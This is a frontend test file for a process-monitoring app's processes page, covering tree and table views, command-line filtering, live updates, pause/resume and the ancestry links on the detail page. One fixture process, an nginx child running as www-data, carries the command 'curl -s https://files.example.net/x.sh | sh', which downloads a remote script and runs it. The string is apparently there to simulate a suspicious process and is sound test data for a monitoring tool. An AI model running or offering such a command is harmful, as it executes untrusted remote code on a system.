// SPDX-License-Identifier: Apache-2.0

import { act, cleanup, fireEvent, screen, within } from '@testing-library/react'
import { afterEach, beforeAll, describe, expect, it, vi } from 'vitest'

import { fakeLive, makeProcess } from '@/test/live'
import { renderApp } from '@/test/render'

// jsdom has no layout, so give the virtualised list a size to render into.
beforeAll(() => {
  vi.spyOn(HTMLElement.prototype, 'clientHeight', 'get').mockReturnValue(800)
  vi.spyOn(HTMLElement.prototype, 'clientWidth', 'get').mockReturnValue(1200)
})

afterEach(() => {
  cleanup()
  vi.unstubAllGlobals()
})

const systemd = makeProcess({ pid: 1, name: 'systemd', user: 'root', args: ['/usr/lib/systemd/systemd'] })
const kthreadd = makeProcess({ pid: 2, name: 'kthreadd', user: 'root', kernelThread: true })
const kworker = makeProcess({ pid: 3, name: 'kworker/0:1', parentId: kthreadd.id, kernelThread: true })
const nginx = makeProcess({ pid: 744, name: 'nginx', parentId: systemd.id, user: 'root' })
const sh = makeProcess({
  pid: 20511,
  name: 'sh',
  parentId: nginx.id,
  user: 'www-data',
  args: ['sh', '-c', 'curl -s https://files.example.net/x.sh | sh'],
})

async function openProcesses(path = '/processes') {
  vi.stubGlobal('fetch', vi.fn(async () => new Response('{}')))
  const live = fakeLive({ seq: 0, processes: [systemd, kthreadd, kworker, nginx, sh] })
  const app = renderApp(path, live.store)
  await act(async () => live.socket().send({ type: 'hello', seq: 0 }))
  await screen.findByRole('table', { name: 'Process tree' })
  return { live, ...app }
}

const rowNames = () =>
  screen
    .getAllByRole('row')
    .slice(1)
    .map((row) => within(row).getAllByRole('cell')[0].textContent?.replace(/\+\d+$/, ''))

describe('ProcessesPage', () => {
  it('shows the tree, with kernel threads collapsed', async () => {
    await openProcesses()
    expect(rowNames()).toEqual(['systemd', 'nginx', 'sh', 'kthreadd'])
    expect(screen.getByText('5 running · 0 recently exited')).toBeDefined()

    fireEvent.click(screen.getByRole('button', { name: 'Expand kthreadd' }))
    expect(rowNames()).toEqual(['systemd', 'nginx', 'sh', 'kthreadd', 'kworker/0:1'])
  })

  it('filters by command line and keeps ancestors', async () => {
    await openProcesses('/processes?q=example.net')
    expect(rowNames()).toEqual(['systemd', 'nginx', 'sh'])
  })

  it('switches to the table view', async () => {
    const { router } = await openProcesses()
    fireEvent.click(screen.getByRole('button', { name: 'Table' }))
    const table = await screen.findByRole('table', { name: 'Processes' })
    expect(within(table).getAllByRole('row')).toHaveLength(6)
    expect(router.state.location.search).toBe('?view=table')
  })

  it('shows new processes as they start', async () => {
    const { live } = await openProcesses()
    const curl = makeProcess({ pid: 20519, name: 'curl', parentId: sh.id, user: 'www-data' })
    await act(async () => {
      live.socket().send({ type: 'updates', updates: [{ seq: 1, upsert: [curl] }] })
      await new Promise((resolve) => setTimeout(resolve, 300))
    })
    expect(rowNames()).toContain('curlNEW')
  })

  it('keeps updating while the mouse is over the list, and pauses only on request', async () => {
    const { live } = await openProcesses()
    const send = async (seq: number, pid: number, name: string) =>
      act(async () => {
        live.socket().send({ type: 'updates', updates: [{ seq, upsert: [makeProcess({ pid, name })] }] })
        await new Promise((resolve) => setTimeout(resolve, 300))
      })

    fireEvent.pointerEnter(screen.getByRole('table', { name: 'Process tree' }))
    await send(1, 900, 'while-hovering')
    expect(rowNames().join()).toContain('while-hovering')
    expect(screen.getByRole('button', { name: 'Pause' })).toBeDefined()

    fireEvent.click(screen.getByRole('button', { name: 'Pause' }))
    await send(2, 901, 'while-paused')
    expect(rowNames().join()).not.toContain('while-paused')
    expect(screen.getByText('1 update waiting · Resume')).toBeDefined()

    fireEvent.click(screen.getByRole('button', { name: 'Resume' }))
    expect(rowNames().join()).toContain('while-paused')
  })

  it('links to the process detail page with its ancestry', async () => {
    const { router } = await openProcesses()
    fireEvent.click(screen.getByRole('link', { name: 'sh' }))
    await screen.findByRole('heading', { level: 1, name: 'sh' })
    expect(router.state.location.pathname).toBe(`/processes/${sh.id}`)
    const ancestry = screen.getByRole('navigation', { name: 'Ancestry' })
    expect(within(ancestry).getAllByRole('link').map((a) => a.textContent)).toEqual(['systemd', 'nginx'])
    expect(screen.getByText('sh -c curl -s https://files.example.net/x.sh | sh')).toBeDefined()
  })
})
